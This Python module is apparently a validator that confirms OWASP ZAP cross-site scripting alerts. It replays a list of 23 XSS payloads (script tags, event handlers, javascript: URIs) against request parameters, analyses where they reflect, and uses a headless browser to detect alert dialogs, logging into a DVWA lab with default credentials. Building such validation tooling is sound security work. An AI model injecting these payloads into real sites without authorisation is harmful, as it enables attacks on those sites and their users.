"""Advanced XSS validation: payload injection + reflection analysis + browser execution.

Merged from: validator.py, reflection_validator.py, execution_validator.py,
injector.py and payloads.py.
"""
import html
import re
import urllib.parse
from dataclasses import dataclass
from typing import Any, Dict, List, Optional

import requests
from playwright.sync_api import sync_playwright

# --------------------------------------------------------------------------- #
# Payload corpus (23 payloads: basic, breakout, event-handler, advanced)
# --------------------------------------------------------------------------- #
PAYLOADS = [
    "</pre><scrIpt>alert(1);</scRipt><pre>",
    "<scrIpt>alert(1);</scRipt>",
    '"><scrIpt>alert(1);</scRipt>',
    "'><scrIpt>alert(1);</scRipt>",
    "<img src=x onerror=alert(1)>",
    '"><img src=x onerror=alert(1)>',
    "<svg onload=alert(1)>",
    '"><svg onload=alert(1)>',
    "';alert(1);'",
    '";alert(1);"',
    ";alert(1)",
    "'-alert(1)-'",
    "<button onclick=alert(1)>",
    "<body onload=alert(1)>",
    '<iframe src="javascript:alert(1)">',
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<math><mtext><table><mglyph src=x onerror=alert(1)>",
    "javascript:alert(1)",
    '<a href="javascript:alert(1)">click</a>',
    "</title><scrIpt>alert(1);</scRipt>",
    "</textarea><scrIpt>alert(1);</scRipt>",
]

_ADVANCED_MARKERS = ("onerror", "onload", "ontoggle", "onfocus", "onclick",
                     ";alert", "';alert", '";alert', "javascript:")


@dataclass
class Response:
    status_code: int
    headers: dict
    body: str


@dataclass
class PayloadResult:
    url: str
    parameter: str
    payload: str
    reflection_detected: bool
    reflection_context: str
    executed: bool
    confirmed_xss: bool
    notes: str = ""


# --------------------------------------------------------------------------- #
# Injection (formerly injector.py)
# --------------------------------------------------------------------------- #
def replay_request(session: requests.Session, method: str, uri: str,
                   param: str, payload: str):
    parsed_url = urllib.parse.urlparse(uri)

    if method.upper() == "GET":
        query_params = urllib.parse.parse_qs(parsed_url.query)
        query_params[param] = [payload]
        new_query = urllib.parse.urlencode(query_params, doseq=True)
        final_url = urllib.parse.urlunparse((
            parsed_url.scheme, parsed_url.netloc, parsed_url.path,
            parsed_url.params, new_query, parsed_url.fragment
        ))
        r = session.get(final_url, timeout=10)
        
    elif method.upper() == "POST":
        # FIX: Define final_url for POST requests too
        final_url = urllib.parse.urlunparse((
            parsed_url.scheme, parsed_url.netloc, parsed_url.path,
            '', '', ''
        ))
        r = session.post(final_url, data={param: payload}, timeout=10)
        
    else:
        raise ValueError(f"Unsupported HTTP method: {method}")

    return Response(status_code=r.status_code, headers=dict(r.headers), body=r.text), final_url


# --------------------------------------------------------------------------- #
# Reflection / context analysis (formerly reflection_validator.py)
# --------------------------------------------------------------------------- #
def _detect_context(body: str, payload: str) -> str:
    idx = body.find(payload)
    if idx < 0:
        return "none"

    before = body[:idx]
    after = body[idx + len(payload):]

    last_script_open = before.rfind("<script")
    last_script_close = before.rfind("</script")
    if last_script_open > last_script_close:
        return "script"

    tag_open = before.rfind("<")
    tag_close = before.rfind(">")
    if tag_open > tag_close:                      # we are inside an HTML tag
        fragment = before[tag_open:]
        if re.search(r"on\w+\s*=\s*['\"]?$", fragment):
            return "event_handler"
        return "attribute"

    if re.search(r"on\w+\s*=", payload) or "alert(1)" in payload:
        return "event_handler"

    return "text"


def analyze_reflection(body: str, payload: str) -> Dict[str, Any]:
    escaped = html.escape(payload)
    raw_reflected = payload in body
    escaped_reflected = (not raw_reflected) and (escaped in body)

    context = _detect_context(body, payload) if raw_reflected else "none"

    return {
        "reflected": raw_reflected,
        "unescaped": raw_reflected,
        "escaped": escaped_reflected,
        "context": context,
    }


# --------------------------------------------------------------------------- #
# Browser execution (formerly execution_validator.py)
# --------------------------------------------------------------------------- #
def _login_dvwa(page, base_url: str) -> None:
    try:
        page.goto(f"{base_url}/login.php", wait_until="domcontentloaded", timeout=15000)
        if page.locator("input[name='username']").count() > 0:
            page.fill("input[name='username']", "admin")
            page.fill("input[name='password']", "password")
            page.click("input[name='Login']")
        page.context.add_cookies([{"name": "security", "value": "low", "url": base_url}])
    except Exception as e:
        print(f"[!] DVWA authentication error: {e}")


def check_execution(url: str, method: str, parameter: str, payload: str, auth_cookies: dict = None) -> bool:
    if method.upper() != "GET":
        return False

    target = url.replace("localhost", "127.0.0.1").replace("host.docker.internal", "127.0.0.1")
    parsed = urllib.parse.urlparse(target)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    executed = False

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            context = browser.new_context()
            
            # FIX: Inject cookies with EXACT casing required by PHP/DVWA
            if auth_cookies:
                cookies = []
                for name, value in auth_cookies.items():
                    # Map orchestrator keys to exact browser cookie names
                    if name == "phpsessid":
                        cookie_name = "PHPSESSID"  # PHP requires uppercase!
                    elif name == "security_level":
                        cookie_name = "security"
                    else:
                        cookie_name = name
                        
                    if cookie_name in ("PHPSESSID", "security"):
                        cookies.append({
                            "name": cookie_name, 
                            "value": str(value), 
                            "domain": "127.0.0.1",
                            "path": "/"
                        })
                if cookies:
                    context.add_cookies(cookies)
                    
            page = context.new_page()

            def on_dialog(dialog):
                nonlocal executed
                executed = True
                dialog.accept()

            page.on("dialog", on_dialog)
            page.goto(target, wait_until="domcontentloaded", timeout=15000)
            page.wait_for_timeout(1000) 
            browser.close()
    except Exception as e:
        print(f"[!] Playwright execution check error: {e}")

    return executed


# --------------------------------------------------------------------------- #
# Main entry point (same signature & output contract as before)
# --------------------------------------------------------------------------- #
def validate_alert(session: requests.Session, alert, zap_host: Optional[str] = None,
                   direct_host: Optional[str] = None, auth_cookies: dict = None) -> Dict[str, Any]:
    raw_results: List[PayloadResult] = []

    total = 0
    reflected = 0
    unescaped = 0
    escaped = 0
    executed_count = 0
    advanced_reflected = 0
    contexts = set()

    for inst in alert.instances:
        uri = inst.uri
        if zap_host and direct_host:
            uri = uri.replace(zap_host, direct_host)

        for payload in PAYLOADS:
            total += 1
            resp, final_url = replay_request(session, inst.method, uri, inst.param, payload)
            info = analyze_reflection(resp.body, payload)

            is_advanced = any(m in payload for m in _ADVANCED_MARKERS)

            executed = False
            if info["reflected"] and info["unescaped"]:
                executed = check_execution(final_url, inst.method, inst.param, payload, auth_cookies)

            if info["reflected"]:
                reflected += 1
                contexts.add(info["context"])
                if is_advanced:
                    advanced_reflected += 1
            if info["unescaped"]:
                unescaped += 1
            if info["escaped"]:
                escaped += 1
            if executed:
                executed_count += 1

            raw_results.append(PayloadResult(
                url=uri,
                parameter=inst.param,
                payload=payload,
                reflection_detected=info["reflected"],
                reflection_context=info["context"],
                executed=executed,
                confirmed_xss=executed,
                notes="" if info["reflected"] else "no reflection",
            ))

    first = alert.instances[0]
    features = {
        "execution_confirmed": executed_count > 0,
        "execution_count": executed_count,
        "execution_ratio": round(executed_count / total, 2) if total else 0.0,
        "num_payloads_reflected": reflected,
        "reflection_ratio": round(reflected / total, 2) if total else 0.0,
        "num_unescaped_reflections": unescaped,
        "num_escaped_reflections": escaped,
        "original_zap_payload_reflected": False,
        "context_diversity": len({c for c in contexts if c != "none"}),
        "script_context": "script" in contexts,
        "event_handler_context": "event_handler" in contexts,
        "attribute_context": "attribute" in contexts,
        "text_context": "text" in contexts,
        "escaped_payloads": escaped,
        "advanced_payloads_reflected": advanced_reflected,
        "risk": alert.risk,
        "confidence": alert.confidence,
        "cwe": alert.cweid,
        "method": first.method,
        "parameter": first.param,
        "total_payloads": total,
        "likely_exploitable_count": unescaped,
        "likely_exploitable_ratio": round(unescaped / total, 2) if total else 0.0,
    }

    return {"features": features, "raw_results": raw_results}